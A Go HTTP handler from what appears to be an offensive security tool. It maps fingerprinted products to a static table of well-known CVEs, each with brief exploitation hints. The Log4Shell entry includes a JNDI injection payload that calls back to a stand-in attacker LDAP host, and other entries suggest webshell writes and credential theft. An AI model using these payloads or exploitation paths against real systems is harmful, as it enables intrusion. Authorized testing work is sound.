package server

import (
	"encoding/json"
	"net/http"
	"strings"
)

// C2 指纹 → CVE 关联 + 利用模块建议（内置确定性模板库）。
//
// 识别到组件与版本后，从内置的高价值 CVE 模板库里匹配出可能适用的已知漏洞，并给出对应的
// 利用方向与知识库关键词。版本匹配为前缀/包含的保守匹配，命中后仍需人工确认版本精确落入
// 受影响区间。模板为离线静态数据，不联网查询。

type cveTemplate struct {
	CVE       string `json:"cve"`
	Product   string `json:"product"`   // 匹配关键词（小写包含匹配）
	Affected  string `json:"affected"`  // 受影响版本区间（人读）
	Title     string `json:"title"`
	Severity  string `json:"severity"`
	Exploit   string `json:"exploit"`   // 利用方向/模块
	KBQuery   string `json:"kb_query"`
}

var cveTemplates = []cveTemplate{
	{"CVE-2021-44228", "log4j", "2.0-beta9 ~ 2.14.1", "Log4Shell JNDI 远程代码执行", "critical", "注入 ${jndi:ldap://attacker/a} 到可被日志记录的输入；LDAP/RMI 回连", "不安全反序列化"},
	{"CVE-2022-22965", "spring", "Spring Framework < 5.3.18 / 5.2.20 (JDK9+)", "Spring4Shell 类加载 RCE", "critical", "通过 class.module.classLoader 构造写入 webshell", "服务端模板注入 SSTI"},
	{"CVE-2022-26134", "confluence", "Confluence < 7.18.1", "Confluence OGNL 注入 RCE", "critical", "URL 路径注入 OGNL 表达式未认证 RCE", "服务端模板注入 SSTI"},
	{"CVE-2017-5638", "struts", "Struts 2.3.5-2.3.31 / 2.5-2.5.10", "Struts2 S2-045 Content-Type OGNL RCE", "critical", "恶意 Content-Type 头触发 OGNL 执行", "命令注入 / RCE"},
	{"CVE-2021-22205", "gitlab", "GitLab CE/EE < 13.10.3", "GitLab ExifTool 未认证 RCE", "critical", "上传恶意图片经 ExifTool 触发 RCE", "任意文件上传"},
	{"CVE-2024-23897", "jenkins", "Jenkins < 2.442 / LTS < 2.426.3", "Jenkins CLI 任意文件读取", "high", "CLI @ 参数读取任意文件，可读密钥升级 RCE", "路径穿越与任意文件读取"},
	{"CVE-2019-11510", "pulse", "Pulse Secure < 9.1R2.1", "Pulse VPN 任意文件读取", "critical", "未认证读取系统文件窃取凭据", "路径穿越与任意文件读取"},
	{"CVE-2018-7600", "drupal", "Drupal < 7.58 / 8.5.1", "Drupalgeddon2 未认证 RCE", "critical", "表单渲染数组注入触发 RCE", "命令注入 / RCE"},
	{"CVE-2021-26855", "exchange", "Exchange 2013/2016/2019", "ProxyLogon SSRF→RCE", "critical", "SSRF 认证绕过链式写 webshell", "服务端请求伪造 SSRF"},
	{"CVE-2020-1472", "netlogon", "Windows Server Netlogon", "Zerologon 域控接管", "critical", "Netlogon 认证绕过置空域控机器账户密码", "失效的访问控制与 IDOR"},
	{"CVE-2023-34362", "moveit", "MOVEit Transfer", "MOVEit SQL 注入→RCE", "critical", "未认证 SQLi 链式 RCE 窃取数据", "SQL 注入"},
	{"CVE-2022-1388", "big-ip", "F5 BIG-IP", "iControl REST 认证绕过 RCE", "critical", "认证绕过执行任意命令", "失效的访问控制与 IDOR"},
}

func (s *Server) cveMatch(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Product string `json:"product"`
		Version string `json:"version"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		writeErr(w, 400, "请求格式错误")
		return
	}
	p := strings.ToLower(strings.TrimSpace(req.Product))
	if p == "" {
		writeErr(w, 400, "缺少 product")
		return
	}
	matches := []cveTemplate{}
	for _, t := range cveTemplates {
		if strings.Contains(p, t.Product) || strings.Contains(t.Product, p) {
			matches = append(matches, t)
		}
	}
	writeJSON(w, 200, map[string]any{
		"product": req.Product,
		"version": req.Version,
		"matches": matches,
		"count":   len(matches),
		"note":    "保守关键词匹配；命中后请人工确认版本精确落入受影响区间，仅限授权目标。",
	})
}
